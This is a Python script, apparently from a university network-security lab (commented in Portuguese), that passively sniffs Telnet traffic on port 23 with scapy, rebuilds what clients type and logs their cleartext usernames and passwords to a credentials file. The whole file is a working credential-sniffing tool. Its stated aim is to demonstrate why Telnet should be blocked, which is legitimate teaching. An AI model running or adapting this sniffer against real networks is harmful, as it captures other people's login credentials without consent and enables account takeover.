#!/usr/bin/env python3
"""Sniffing de passwords em Telnet (TP1, task 2.1C) — cenario telnet_password_sniffing.

Corre no atacante (tp4-atacante, 10.44.10.20). Escuta a LAN dos clientes e
reconstroi o que o cliente escreve na sessao Telnet (porta 23), incluindo o
utilizador e a password em texto limpo. O Telnet nao cifra nada, por isso quem
partilha o segmento de rede ve as credenciais.

Observacao passiva: este programa nao gera pacotes, apenas escuta. A firewall
nao consegue ver o observador. A defesa do TP4 e preventiva — bloquear o Telnet
no perfil protegido (perfil `defendida`), rotulada telnet_password_sniffing.

Uso (dentro do atacante):
    python3 /ataques/telnet_sniffing/sniffer_telnet.py [iface]

A saida vai para o terminal e para /ataques/telnet_sniffing/saida/credenciais-<ts>.log
"""

import datetime
import os
import sys

from scapy.all import IP, TCP, Raw, sniff

CLIENTE_TELNET = {}  # (src, sport) -> bytes escritos pelo cliente


def agora():
    return datetime.datetime.now().strftime("%Y-%m-%dT%H:%M:%S")


def main():
    iface = sys.argv[1] if len(sys.argv) > 1 else "eth0"
    pasta = os.path.join(os.path.dirname(os.path.abspath(__file__)), "saida")
    os.makedirs(pasta, exist_ok=True)
    caminho = os.path.join(pasta, f"credenciais-{agora().replace(':', '')}.log")
    registo = open(caminho, "a", encoding="utf-8", buffering=1)

    def linha(texto):
        print(texto, flush=True)
        registo.write(texto + "\n")

    linha(f"[{agora()}] A escutar Telnet (tcp/23) em {iface}. Ctrl-C para terminar.")
    linha(f"[{agora()}] Registo em {caminho}")

    def ao_pacote(pkt):
        if TCP not in pkt or Raw not in pkt:
            return
        # Apenas o sentido cliente -> servidor (o que o utilizador escreve).
        if pkt[TCP].dport != 23:
            return
        dados = bytes(pkt[Raw].load)
        chave = (pkt[IP].src, pkt[TCP].sport)
        texto = dados.decode("latin-1")
        visivel = "".join(c if c.isprintable() else {"\r": "", "\n": "⏎"}.get(c, ".")
                          for c in texto)
        if visivel:
            linha(f"[{agora()}] {pkt[IP].src}:{pkt[TCP].sport} -> {pkt[IP].dst}:23  {visivel}")
        # Reconstroi a linha completa (o Telnet envia tecla a tecla).
        acumulado = CLIENTE_TELNET.get(chave, b"") + dados
        while b"\n" in acumulado:
            completa, acumulado = acumulado.split(b"\n", 1)
            texto_linha = completa.decode("latin-1").strip("\r")
            if texto_linha:
                linha(f"[{agora()}]   >> linha reconstruida: {texto_linha!r}")
        CLIENTE_TELNET[chave] = acumulado

    try:
        sniff(iface=iface, filter="tcp port 23", prn=ao_pacote, store=False)
    except KeyboardInterrupt:
        pass
    finally:
        linha(f"[{agora()}] Sniffer terminado.")
        registo.close()


if __name__ == "__main__":
    main()
